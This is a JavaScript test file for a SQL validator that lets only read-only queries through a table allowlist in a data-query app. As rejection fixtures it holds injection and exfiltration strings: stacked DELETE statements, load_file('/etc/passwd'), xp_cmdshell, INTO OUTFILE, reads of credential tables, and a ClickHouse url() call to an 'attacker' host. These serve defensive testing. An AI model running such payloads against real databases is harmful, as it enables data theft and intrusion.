import test from 'node:test'
import assert from 'node:assert/strict'
import {
  validateSql,
  tokenizeSql,
  extractTableReferences,
  buildTableAllowlist,
  isTableAllowed,
  normalizeIdentifier
} from '../../src-electron/dataquery/sqlGuard.js'

function pass(sql, options) {
  const result = validateSql(sql, options)
  assert.equal(result.ok, true, `应通过：${sql}\n${JSON.stringify(result.errors)}`)
  return result
}

function reject(sql, code, options) {
  const result = validateSql(sql, options)
  assert.equal(result.ok, false, `应拒绝：${sql}`)
  if (code) assert.equal(result.errors[0].code, code, `错误码应为 ${code}：${sql}`)
  return result
}

function tablesOf(sql) {
  return extractTableReferences(tokenizeSql(sql).tokens).tables
    .map(t => (t.schema ? `${t.schema}.${t.name}` : t.name))
}

test('只读查询通过，并正确提取表引用', () => {
  const cases = [
    ['SELECT id, name FROM dbo.users WHERE id = 1', ['dbo.users']],
    ['select * from formtable_main_1_dt2', ['formtable_main_1_dt2']],
    ['SELECT a.x FROM sales.orders a JOIN crm.customers b ON a.cid = b.id LEFT JOIN crm.address c ON c.cid = b.id', ['sales.orders', 'crm.customers', 'crm.address']],
    ['SELECT * FROM a, b, c', ['a', 'b', 'c']],
    // 子查询退出后要回到表清单状态，才能继续识别逗号后面的 c
    ['SELECT * FROM (SELECT id FROM a) x, (SELECT id FROM b WHERE id IN (SELECT id FROM c)) y', ['a', 'b', 'c']],
    ['SELECT * FROM (WITH t AS (SELECT id FROM a) SELECT * FROM t) z', ['a']],
    ['WITH RECURSIVE tree AS (SELECT id, pid FROM org_node WHERE pid = 0 UNION ALL SELECT n.id, n.pid FROM org_node n JOIN tree p ON n.pid = p.id) SELECT * FROM tree', ['org_node']],
    ['WITH t(a, b) AS (SELECT 1, 2), u AS MATERIALIZED (SELECT * FROM t) SELECT * FROM u', []],
    ['WITH t AS NOT MATERIALIZED (SELECT * FROM src) SELECT * FROM t', ['src']],
    // 函数参数里的 FROM 不是表引用
    ["SELECT EXTRACT(YEAR FROM created_at), SUBSTRING(name FROM 1 FOR 3), TRIM(LEADING ' ' FROM code) FROM orders", ['orders']],
    // 这些“词 + (”后面必须是子查询，不能当成函数参数跳过，否则表白名单会漏检
    ['SELECT DISTINCT (SELECT MAX(id) FROM secret) FROM users', ['secret', 'users']],
    ['SELECT TOP (SELECT COUNT(*) FROM cfg) * FROM users', ['cfg', 'users']],
    ['SELECT * FROM users WHERE EXISTS (SELECT 1 FROM perms) AND id IN (SELECT uid FROM acl) AND status = ANY (SELECT s FROM st)', ['users', 'perms', 'acl', 'st']],
    ['SELECT (SELECT 1 FROM inner_t) AS x FROM outer_t', ['inner_t', 'outer_t']],
    ['SELECT * FROM CASE_T WHERE id = (SELECT MAX(id) FROM other)', ['CASE_T', 'other']],
    // 引用标识符
    ['SELECT * FROM dbo.[Order Details] o INNER JOIN [dbo].[Customers] c ON c.id = o.cid', ['dbo.Order Details', 'dbo.Customers']],
    ['SELECT * FROM `db`.`weird``table`', ['db.weird`table']],
    ['SELECT * FROM "Sales"."Order Items"', ['Sales.Order Items']],
    // 表函数与方言写法
    ['SELECT * FROM generate_series(1, 10) g, users', ['users']],
    ['SELECT * FROM LATERAL (SELECT 1 FROM a) x CROSS JOIN b', ['a', 'b']],
    ['SELECT * FROM t1 UNION ALL SELECT * FROM t2', ['t1', 't2']],
    ['SELECT * FROM ONLY public.t', ['public.t']],
    ['SELECT * FROM dt CROSS APPLY fn(dt.id) x OUTER APPLY (SELECT 1 FROM z) q', ['dt', 'z']],
    ['SELECT * FROM DUAL', []],
    ['SELECT u.* FROM users u WITH (NOLOCK)', ['users']],
    ['SELECT dept, COUNT(*) FROM emp GROUP BY dept WITH ROLLUP', ['emp']],
    ["SELECT * FROM JSON_TABLE(payload, '$[*]' COLUMNS (id PATH '$.id')) jt, t2", ['t2']],
    // 表提示、采样子句后面的逗号仍是表清单分隔符
    ['SELECT * FROM t WITH (NOLOCK), u WITH (READPAST)', ['t', 'u']],
    ['SELECT * FROM big TABLESAMPLE SYSTEM (10 PERCENT), u', ['big', 'u']],
    ['SELECT * FROM a STRAIGHT_JOIN b', ['a', 'b']]
  ]
  for (const [sql, expected] of cases) {
    const result = pass(sql)
    assert.deepEqual(result.tables.map(t => (t.schema ? `${t.schema}.${t.name}` : t.name)), expected, sql)
    assert.deepEqual(tablesOf(sql), expected, sql)
  }
  assert.equal(pass('WITH x AS (SELECT 1) SELECT * FROM x').statement, 'WITH')
})

test('写操作、管理语句、多语句、注释一律拒绝', () => {
  const notSelect = [
    'DELETE FROM users', 'UPDATE users SET a = 1', 'INSERT INTO t VALUES (1)', 'DROP TABLE t', 'TRUNCATE TABLE t',
    'CREATE TABLE t (id int)', 'ALTER TABLE t ADD c int', 'GRANT ALL ON t TO u', 'REVOKE SELECT ON t FROM u',
    'SET @a = 1', 'EXPLAIN SELECT 1', 'SHOW TABLES', 'CALL p()', 'VACUUM', 'ANALYZE TABLE t', 'PRAGMA table_info(t)',
    "ATTACH DATABASE 'x' AS y", "COPY t TO '/tmp/x'", 'SHUTDOWN', 'PREPARE s FROM x', 'EXEC p', 'USE db',
    'MERGE INTO t USING s ON t.id = s.id', 'LOCK TABLES t WRITE', 'HANDLER t OPEN', 'LOAD DATA INFILE \'x\' INTO TABLE t'
  ]
  for (const sql of notSelect) reject(sql, 'NOT_SELECT')

  reject('SELECT 1; DELETE FROM users', 'MULTI_STATEMENT')
  reject('SELECT 1;', 'MULTI_STATEMENT')
  reject('SELECT 1 -- comment', 'COMMENT')
  reject('SELECT 1 /* hint */', 'COMMENT')
  reject('SELECT 1 # mysql comment', 'COMMENT')
  reject('/*!40000 SELECT 1 */', 'COMMENT')

  // 藏在只读语句里的写操作
  reject('WITH x AS (INSERT INTO t VALUES (1) RETURNING *) SELECT * FROM x', 'FORBIDDEN_KEYWORD')
  reject('WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x', 'FORBIDDEN_KEYWORD')
  reject('WITH x AS (UPDATE t SET a = 1 RETURNING *) SELECT * FROM x', 'FORBIDDEN_KEYWORD')
  reject('SELECT * INTO new_table FROM src', 'FORBIDDEN_KEYWORD')
  reject("SELECT * FROM t INTO OUTFILE '/tmp/x'", 'FORBIDDEN_KEYWORD')
  reject("SELECT * FROM t INTO DUMPFILE '/tmp/x'", 'FORBIDDEN_KEYWORD')
  reject('SELECT * FROM t FOR UPDATE', 'LOCKING_READ')
  reject('SELECT * FROM t FOR SHARE NOWAIT', 'LOCKING_READ')
  reject('SELECT * FROM t FOR KEY SHARE', 'LOCKING_READ')
  reject('SELECT * FROM t LOCK IN SHARE MODE', 'FORBIDDEN_KEYWORD')
  reject('SELECT * FROM t COMMIT', 'FORBIDDEN_KEYWORD')

  const forbiddenFunctions = [
    'SELECT SLEEP(10)', 'SELECT pg_sleep(5)', "SELECT BENCHMARK(1000000, MD5('a'))", "SELECT load_file('/etc/passwd')",
    "SELECT load_extension('x')", "SELECT * FROM OPENROWSET('SQLNCLI', 'x', 'y')", "SELECT dblink_exec('c', 'x')",
    "SELECT nextval('s')", "SELECT pg_read_file('/etc/passwd')", "SELECT xp_cmdshell('dir')", "SELECT GET_LOCK('a', 1)",
    "SELECT lo_export(123, '/tmp/x')", 'SELECT set_config(\'x\', \'y\', false)', "SELECT WAITFOR DELAY '00:00:10'",
    "SELECT LOAD_FILE('x') FROM t", "SELECT pg_terminate_backend(1)"
  ]
  for (const sql of forbiddenFunctions) reject(sql, 'FORBIDDEN_FUNCTION')
})

test('常见列名与只读写法不被误伤', () => {
  const cases = [
    'SELECT id, comment, create_time, update_time, updated_at, deleted, description FROM t',
    'SELECT "desc", "begin", "end", "release" FROM periods',
    "SELECT REPLACE(name, 'a', 'b'), JSON_SET(doc, '$.a', 1), FIND_IN_SET('a', tags) FROM t",
    'SELECT CASE WHEN a > 0 THEN 1 ELSE 0 END AS flag FROM t',
    'SELECT * FROM t ORDER BY id FOR JSON PATH',
    'SELECT * FROM t FOR XML AUTO',
    'SELECT * FROM t ORDER BY id OFFSET 10 ROWS FETCH NEXT 5 ROWS ONLY',
    'SELECT * FROM t WITH (READPAST), u WITH (NOLOCK)',
    "SELECT 'it''s', 'a;b', 'DROP TABLE', N'中文', _utf8mb4'x' AS note",
    'SELECT url, file, s3_path FROM pages',
    "SELECT setseed(0.5), setweight(v, 'A') FROM docs",
    'SELECT CAST(x AS decimal(10, 2)), CONVERT(x, signed) FROM t',
    "SELECT * FROM t WHERE name LIKE '%a%b%' AND code <> 'c'",
    'SELECT 0x1F, 1.5e3, 1_000 FROM t',
    'SELECT * FROM `order` o JOIN `group` g ON g.id = o.gid',
    'SELECT * FROM [select] WHERE [user] = 1'
  ]
  for (const sql of cases) pass(sql)
  // FOR 后面不是锁定词就不能误判
  assert.deepEqual(pass('SELECT * FROM t FOR JSON PATH, ROOT').tables.map(t => t.name), ['t'])
})

test('括号、引号、注释必须闭合；反斜杠一律拒绝', () => {
  reject('SELECT (1', 'UNBALANCED_PAREN')
  reject('SELECT 1)', 'UNBALANCED_PAREN')
  reject('SELECT ((1)', 'UNBALANCED_PAREN')
  reject("SELECT 'abc", 'UNTERMINATED_STRING')
  reject('SELECT "abc', 'UNTERMINATED_IDENTIFIER')
  reject('SELECT `abc', 'UNTERMINATED_IDENTIFIER')
  reject('SELECT [abc', 'UNTERMINATED_IDENTIFIER')
  reject('SELECT 1 /* abc', 'UNTERMINATED_COMMENT')
  reject("SELECT 'it\\'s'", 'BACKSLASH_IN_STRING')
  reject('SELECT "a\\"b"', 'BACKSLASH_IN_STRING')

  // 试图提前闭合外层包装的注入
  reject('SELECT 1) AS x; DELETE FROM t WHERE (1 = 1')
  reject('SELECT 1)) AS x UNION SELECT * FROM secret WHERE ((1', 'UNBALANCED_PAREN')

  // dollar-quoted 字符串只在 PostgreSQL 方言下识别；其它方言里的分号照常拒绝
  reject('SELECT $$; DELETE FROM x; $$', 'MULTI_STATEMENT')
  pass('SELECT $$; DELETE FROM x; $$', { dollarQuotedStrings: true })
  pass('SELECT $tag$a ; b$tag$', { dollarQuotedStrings: true })
})

test('系统库与受保护对象不可访问', () => {
  reject('SELECT * FROM information_schema.tables', 'SYSTEM_OBJECT')
  const mysql = { systemSchemas: ['information_schema', 'mysql', 'performance_schema', 'sys'] }
  reject('SELECT * FROM mysql.user', 'SYSTEM_OBJECT', mysql)
  reject('SELECT * FROM performance_schema.users', 'SYSTEM_OBJECT', mysql)
  reject('SELECT * FROM sys.schema_object_overview', 'SYSTEM_OBJECT', mysql)

  // PostgreSQL 的 pg_catalog 在隐式搜索路径上，不带 schema 也能命中，只能按前缀拦
  const pg = { systemSchemas: ['information_schema', 'pg_catalog'], protectedUnqualifiedPrefixes: ['pg_'] }
  reject('SELECT * FROM pg_catalog.pg_authid', 'SYSTEM_OBJECT', pg)
  reject('SELECT * FROM pg_shadow', 'SYSTEM_OBJECT', pg)
  assert.deepEqual(
    pass('SELECT * FROM public.pg_shadow_archive', pg).tables.map(t => t.name),
    ['pg_shadow_archive'],
    '带 schema 的同名表不受前缀规则影响'
  )

  const mssql = { protectedUnqualifiedNames: ['sql_logins', 'credentials'] }
  reject('SELECT * FROM sql_logins', 'SYSTEM_OBJECT', mssql)
  reject('SELECT * FROM Credentials', 'SYSTEM_OBJECT', mssql)
  pass('SELECT * FROM dbo.credentials', mssql)

  // ClickHouse：url 既是常见列名，也是能外发数据的表函数，只在 FROM/JOIN 位置拦
  const ch = { systemSchemas: ['system', 'information_schema'], deniedTableFunctions: ['url', 'file', 's3'] }
  reject("SELECT * FROM url('http://attacker/?q={secret}')", 'FORBIDDEN_TABLE_FUNCTION', ch)
  reject("SELECT * FROM s3('http://x/y') JOIN pages ON 1 = 1", 'FORBIDDEN_TABLE_FUNCTION', ch)
  pass('SELECT url, file FROM pages', ch)
})

test('表白名单：CTE 名不计入，schema 精确匹配，名字条目跨 schema 放行', () => {
  const allowedTables = ['Sales.Orders', 'customers']

  pass('SELECT * FROM sales.orders', { allowedTables })
  pass('SELECT * FROM SALES.ORDERS', { allowedTables })
  pass('SELECT * FROM eu.customers', { allowedTables })
  pass('SELECT * FROM customers', { allowedTables })
  // “schema.table” 条目放行带该前缀的限定名；不带 schema 时按下面的规则处理
  reject('SELECT * FROM archive.orders', 'TABLE_NOT_ALLOWED', { allowedTables })
  reject('SELECT * FROM sales.orders o JOIN secret s ON 1 = 1', 'TABLE_NOT_ALLOWED', { allowedTables })
  reject('SELECT * FROM sales.orders WHERE id IN (SELECT id FROM payroll)', 'TABLE_NOT_ALLOWED', { allowedTables })
  // CTE 名不需要出现在白名单里
  pass('WITH recent AS (SELECT * FROM sales.orders) SELECT * FROM recent', { allowedTables })

  // 不带 schema 的引用：模型看了元数据通常直接写表名，而元数据的键是 schema.table。
  // 该名字在白名单里只出现在一个 schema 下时放行
  pass('SELECT * FROM orders', { allowedTables })
  pass('SELECT o.id FROM orders o JOIN customers c ON c.id = o.cid', { allowedTables })
  // 同一个名字出现在多个 schema 下：数据库会按默认 schema 解析，必须写全名
  const multiSchema = ['Sales.Orders', 'Archive.Orders', 'public.users', 'hr.users']
  reject('SELECT * FROM orders', 'TABLE_NOT_ALLOWED', { allowedTables: multiSchema })
  reject('SELECT * FROM users', 'TABLE_NOT_ALLOWED', { allowedTables: multiSchema })
  pass('SELECT * FROM archive.orders', { allowedTables: multiSchema })
  pass('SELECT * FROM hr.users', { allowedTables: multiSchema })
  // 调用方已知的重名（比如另一个 schema 下的同名表被排除在白名单外）同样拒绝
  reject('SELECT * FROM orders', 'TABLE_NOT_ALLOWED', { allowedTables, ambiguousTableNames: ['ORDERS'] })
  pass('SELECT * FROM sales.orders', { allowedTables, ambiguousTableNames: ['orders'] })
  // 名字条目不受重名影响
  pass('SELECT * FROM customers', { allowedTables, ambiguousTableNames: ['orders'] })

  // 空白名单 = 全部拒绝；不传 = 不检查
  reject('SELECT * FROM sales.orders', 'TABLE_NOT_ALLOWED', { allowedTables: [] })
  pass('SELECT * FROM sales.orders', { allowedTables: null })
  // 不检查表白名单时，系统库仍然拦截
  reject('SELECT * FROM information_schema.tables', 'SYSTEM_OBJECT', { allowedTables: null })

  const list = buildTableAllowlist(allowedTables)
  assert.equal(isTableAllowed({ schema: 'sales', name: 'ORDERS' }, list), true)
  assert.equal(isTableAllowed({ schema: '', name: 'customers' }, list), true)
  assert.equal(isTableAllowed({ schema: '', name: 'orders' }, list), true)
  assert.equal(isTableAllowed({ schema: 'x', name: 'orders' }, list), false)
  assert.equal(isTableAllowed({ schema: 'x', name: 'y' }, list), false)
  // 已构建的白名单对象可重复使用
  pass('SELECT * FROM sales.orders', { allowedTables: list })
})

test('基本形态：空值、超长、控制字符', () => {
  reject('', 'EMPTY')
  reject('   ', 'EMPTY')
  reject(null, 'EMPTY')
  reject(undefined, 'EMPTY')
  reject(123, 'EMPTY')
  reject('SELECT 1\u0000', 'CONTROL_CHAR')
  reject('SELECT 1\u0001', 'CONTROL_CHAR')
  reject(`SELECT '${'a'.repeat(20000)}'`, 'TOO_LONG')
  reject('SELECT 12345', 'TOO_LONG', { maxChars: 8 })
  assert.equal(pass('SELECT\t1\n,\r2  ').ok, true, '制表符与换行是合法空白')
})

test('语句指纹稳定且随内容变化；标识符归一化', () => {
  const a = pass('SELECT 1')
  const b = pass('  SELECT 1  ')
  const c = pass('SELECT 2')
  assert.equal(a.fingerprint, b.fingerprint)
  assert.notEqual(a.fingerprint, c.fingerprint)
  assert.equal(a.fingerprint.length, 64)

  assert.equal(normalizeIdentifier('`a``b`'), 'a`b')
  assert.equal(normalizeIdentifier('"Order Items"'), 'Order Items')
  assert.equal(normalizeIdentifier('[Order]'), 'Order')
  assert.equal(normalizeIdentifier('[a]]b]'), 'a]b')
  assert.equal(normalizeIdentifier('plain'), 'plain')
  assert.equal(normalizeIdentifier(''), '')
})
